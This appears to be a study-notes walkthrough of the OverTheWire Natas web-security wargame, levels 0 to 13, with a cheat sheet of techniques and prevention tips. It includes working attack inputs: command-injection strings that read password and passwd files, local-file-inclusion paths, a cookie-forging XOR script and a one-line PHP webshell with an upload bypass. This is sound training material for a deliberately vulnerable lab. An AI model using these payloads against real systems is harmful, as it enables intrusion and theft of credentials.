# Natas

Natas is a web security wargame at [overthewire.org/wargames/natas](https://overthewire.org/wargames/natas/) that teaches the basics of server-side web vulnerabilities. Each level runs as a website; you use the credentials from the previous level to log in and find the next password.

**URL pattern:** `http://natasN.natas.labs.overthewire.org`  
**Username:** `natasN`  
**Password:** found in `solution` (line N+1 = password for natasN+1)

All passwords are also stored at `/etc/natas_webpass/natasN` on the server.

---

## Level-by-level summary

### Level 0 → 1: View page source
- Password is in an HTML comment in the page source.
- **How:** `Ctrl+U` or right-click → View Page Source
- **Concepts:** HTML comments (`<!-- -->`), page source inspection

### Level 1 → 2: View source with right-click disabled
- JavaScript blocks right-click, but keyboard shortcut still works.
- **How:** `Ctrl+U` to view source directly
- **Concepts:** Client-side controls are trivially bypassed; JS cannot block browser features

### Level 2 → 3: Directory listing / exposed files
- Source references `files/pixel.png`; navigating to `files/` reveals a directory listing with `users.txt`.
- **How:** Browse to `http://natas2.natas.labs.overthewire.org/files/`
- **Concepts:** Missing directory index protection; never store sensitive files in web root

### Level 3 → 4: robots.txt disclosure
- No files are linked in source, but `robots.txt` reveals a secret directory that contains `users.txt`.
- **How:** Browse to `/robots.txt`, find the disallowed path, navigate there
- **Concepts:** `robots.txt` is public and tells attackers exactly what you're trying to hide; security through obscurity fails

### Level 4 → 5: HTTP Referer header spoofing
- Page checks that you arrived from `natas5`'s URL via the `Referer` header.
- **How:** Use curl or browser devtools to set `Referer: http://natas5.natas.labs.overthewire.org/`
  ```bash
  curl -u natas4:<password> http://natas4.natas.labs.overthewire.org/ \
    -H "Referer: http://natas5.natas.labs.overthewire.org/"
  ```
- **Concepts:** `Referer` is a client-controlled header; never use it for access control

### Level 5 → 6: Cookie manipulation
- Server checks a cookie `isloggedin=0`; setting it to `1` grants access.
- **How:** Browser devtools → Application → Cookies → change `isloggedin` to `1`, reload
- **Concepts:** Cookies are client-controlled; never trust them for auth without signing/verification

### Level 6 → 7: Source code disclosure / secret in include file
- Page source shows a PHP `include` of `includes/secret.inc`; that file contains the secret string you must submit.
- **How:** Browse to `http://natas6.natas.labs.overthewire.org/includes/secret.inc`
- **Concepts:** Included PHP files that are web-accessible can leak source if `.inc` isn't protected; use `.php` extension or restrict access

### Level 7 → 8: Local File Inclusion (LFI)
- Page loads content via `?page=home`; the parameter is passed directly to PHP's `include()`.
- Source hint says the password is at `/etc/natas_webpass/natas8`.
- **How:** `http://natas7.natas.labs.overthewire.org/?page=/etc/natas_webpass/natas8`
- **Concepts:** LFI — unsanitised file path passed to `include()`/`require()`; can read arbitrary server files

### Level 8 → 9: Encoding / reverse engineering a secret
- PHP source is shown; the secret is stored as an encoded string. Encoding pipeline:
  1. `bin2hex()`
  2. `strrev()`
  3. `base64_encode()`
- **How:** Reverse the pipeline on the stored value:
  ```php
  base64_decode() → strrev() → hex2bin()
  ```
  Or in bash:
  ```bash
  echo "3d3d516343746d4d6d6c315669563362" | xxd -r -p | rev | base64 -d
  ```
- **Concepts:** Security through obscurity with encoding (not encryption); always reversible without a key

### Level 9 → 10: Command injection (unrestricted)
- Search box passes input directly to a shell `grep` command with no sanitisation.
- **How:** Submit `. /etc/natas_webpass/natas10 #` which becomes:
  ```bash
  grep -i . /etc/natas_webpass/natas10 # dictionary.txt
  ```
- **Concepts:** Command injection — user input interpolated into shell commands; `.` matches everything in grep; `#` comments out the rest

### Level 10 → 11: Command injection (filtered)
- Same as level 9 but `;`, `|`, and `&` are blocked.
- **How:** No need for separators — abuse grep's multi-file argument:
  Submit `. /etc/natas_webpass/natas11` which becomes:
  ```bash
  grep -i . /etc/natas_webpass/natas11 dictionary.txt
  ```
- **Concepts:** Incomplete blacklist filtering; grep accepts multiple filenames natively so injection still works without shell metacharacters

### Level 11 → 12: XOR cookie encryption
- Cookie stores JSON preferences XOR-encrypted with a key, then base64-encoded. Source is provided.
- **How:**
  1. Decode the default cookie from base64
  2. XOR with the known plaintext `{"showpassword":"no","bgcolor":"#ffffff"}` to recover the key
  3. Build a new JSON `{"showpassword":"yes","bgcolor":"#ffffff"}`, XOR with the recovered key, base64-encode
  4. Set the cookie to the new value
  ```python
  import base64
  def xor(data, key):
      return bytes(a ^ ord(key[i % len(key)]) for i, a in enumerate(data))
  cookie = base64.b64decode("<cookie_value>")
  known = b'{"showpassword":"no","bgcolor":"#ffffff"}'
  key = xor(cookie, known)  # recover repeating key
  payload = b'{"showpassword":"yes","bgcolor":"#ffffff"}'
  print(base64.b64encode(xor(payload, key)).decode())
  ```
- **Concepts:** XOR "encryption" with a static key is trivially broken with known plaintext; cookies must be signed (HMAC) not just encoded

### Level 12 → 13: Unrestricted file upload
- Form uploads an image but the server uses a client-supplied filename in the POST body to determine the saved name.
- **How:** Intercept the upload request (Burp/devtools), change the hidden `filename` field from `.jpg` to `.php`, upload a PHP webshell:
  ```php
  <?php echo shell_exec($_GET['cmd']); ?>
  ```
  Then browse to the uploaded path with `?cmd=cat /etc/natas_webpass/natas13`
- **Concepts:** Never trust client-supplied filenames or extensions; validate MIME type server-side; store uploads outside web root

---

## Key tools & concepts reference

### Recon & source inspection
| Technique | How |
|---|---|
| View page source | `Ctrl+U` in browser |
| Check robots.txt | Browse to `/robots.txt` |
| Directory listing | Browse to a directory path if indexes aren't disabled |
| Find linked files | Grep source for `src=`, `href=`, `include` |

### HTTP manipulation
| Tool / Header | Notes |
|---|---|
| `curl -u user:pass URL` | Basic auth request |
| `-H "Header: value"` | Set arbitrary request header |
| `Referer` | Client-controlled; never trust for access control |
| Browser devtools | Network tab to inspect/replay requests; Application tab for cookies |
| Burp Suite / OWASP ZAP | Intercept and modify requests in-flight |

### Cookies
| Concept | Notes |
|---|---|
| Cookies are client-controlled | Never use raw cookie values for auth/authorization |
| Unsigned cookies | Trivially modified; must use HMAC (e.g. signed sessions) |
| XOR "encryption" | Broken with known plaintext attack; key = ciphertext XOR plaintext |

### File inclusion (LFI)
| Pattern | Example |
|---|---|
| Unsanitised `include($_GET['page'])` | `?page=/etc/passwd` |
| Read any server file | `?page=/etc/natas_webpass/natasN` |
| Prevention | Whitelist allowed pages; never pass user input to `include`/`require` |

### Command injection
| Technique | Example payload |
|---|---|
| Append extra command | `; cat /etc/passwd` |
| Comment out remainder | `injected_arg # rest ignored` |
| Grep multi-file abuse | `. /etc/natas_webpass/natasN` (no metachar needed) |
| Prevention | Use parameterized APIs (`escapeshellarg`); avoid shell calls entirely |

### File upload
| Attack | Technique |
|---|---|
| Extension bypass | Change hidden filename field from `.jpg` to `.php` |
| Webshell | `<?php echo shell_exec($_GET['cmd']); ?>` |
| Prevention | Validate extension + MIME server-side; store uploads outside web root; rename files |

### Encoding & crypto
| Method | Tool |
|---|---|
| base64 decode | `base64 -d` / `base64_decode()` |
| Hex to binary | `xxd -r -p` / `hex2bin()` |
| Reverse string | `rev` / `strrev()` |
| XOR known-plaintext | `key = ciphertext XOR known_plaintext` |
| Python one-liner | `bytes(a^b for a,b in zip(ct, pt))` |
